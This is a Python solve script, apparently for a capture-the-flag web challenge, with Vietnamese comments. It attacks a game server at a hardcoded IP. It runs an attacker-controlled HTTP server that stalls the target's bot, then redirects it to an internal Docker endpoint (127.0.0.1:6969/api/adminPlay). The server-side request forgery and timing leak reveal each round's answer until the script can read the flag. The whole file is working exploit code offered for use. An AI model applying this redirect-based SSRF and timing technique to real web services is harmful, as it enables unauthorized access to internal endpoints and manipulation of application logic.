import time
import requests
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# [!] IP CỦA SERVER CTF
TARGET_URL = "http://46.225.117.62:30011" 
TUNNEL_URL = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else ""
ATTACKER_PORT = 8000

# if not TUNNEL_URL.startswith("https://"):
#     print("[-] LỖI: Nhớ dùng https:// nha ông!")
#     sys.exit(1)

class BotHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        try:
            # [!] TUYỆT KỸ SLOWLORIS: Gửi tín hiệu ngay lập tức để Tunnel không bị Timeout
            self.wfile.write(b"HTTP/1.1 302 Found\r\n")
            self.wfile.flush()
            
            # Thong thả giam lỏng Bot 2.1s để vắt kiệt thời gian của Node.js
            time.sleep(2.1)
            
            # Trả nốt header điều hướng về IP nội bộ của Docker
            self.wfile.write(b"Location: http://127.0.0.1:6969/api/adminPlay\r\n")
            self.wfile.write(b"Connection: close\r\n")
            self.wfile.write(b"\r\n")
            self.wfile.flush()
        except:
            pass # Bỏ qua nếu có lỗi đứt mạng giữa chừng

    def log_message(self, format, *args): pass

def start_server():
    server = ThreadingHTTPServer(('0.0.0.0', ATTACKER_PORT), BotHandler)
    server.serve_forever()

def solve():
    s = requests.Session()
    username = f"pwn_{int(time.time())}"
    try:
        s.post(f"{TARGET_URL}/api/register", json={"username": username, "password": "123"}, timeout=5)
        s.post(f"{TARGET_URL}/api/login", json={"username": username, "password": "123"}, timeout=5)
        print(f"[*] Cấp tài khoản Thần Bài: {username}")
    except:
        print("[-] Lỗi kết nối. Khởi động lại Server CTF!")
        return

    threading.Thread(target=start_server, daemon=True).start()
    time.sleep(1)

    print("[*] Áp dụng chiến thuật Nhỏ Giọt Chống Timeout...")
    
    current_score = 0
    round_num = 1
    
    while current_score < 777:
        print(f"\n[-] Vòng {round_num}: Gửi 1 âm binh đi do thám...")
        try:
            res = s.post(f"{TARGET_URL}/api/hint", json={"url": f"{TUNNEL_URL}/{round_num}"}, timeout=15)
            msg = res.json().get('msg', '')
            
            if "never executed" in msg or "CROSS" in msg:
                action = "cross"
            elif "WAIT" in msg or "Joana" in msg:
                action = "wait"
            else:
                print(f"[-] Bot báo lỗi lạ: {msg} -> Mạng hơi lag, bỏ qua ván này!")
                continue
                
            play_res = s.post(f"{TARGET_URL}/api/play", json={"action": action}, timeout=5).json()
            gained = play_res.get('gained', 0)
            
            if gained > 0:
                current_score += gained
            else:
                current_score = 0 
                
            print(f"[+] Tiên tri là '{action.upper()}' -> Phang luôn! Lượm {gained}đ. Tổng: {current_score}đ")
            
        except Exception as e:
            print(f"[-] Mất mạng ở vòng {round_num}: {e}")
            
        round_num += 1

    print("\n[*] Đã đủ 777 điểm chốt hạ! Đang lấy cờ...")
    time.sleep(1)
    try:
        me = s.get(f"{TARGET_URL}/api/me").json()
        print("[🎉] KẾT QUẢ CUỐI CÙNG:", me)
        if me.get('flag'):
            print("-" * 50)
            print("🚩 FLAG LÀ:", me['flag'])
            print("-" * 50)
    except:
        pass

if __name__ == "__main__":
    solve()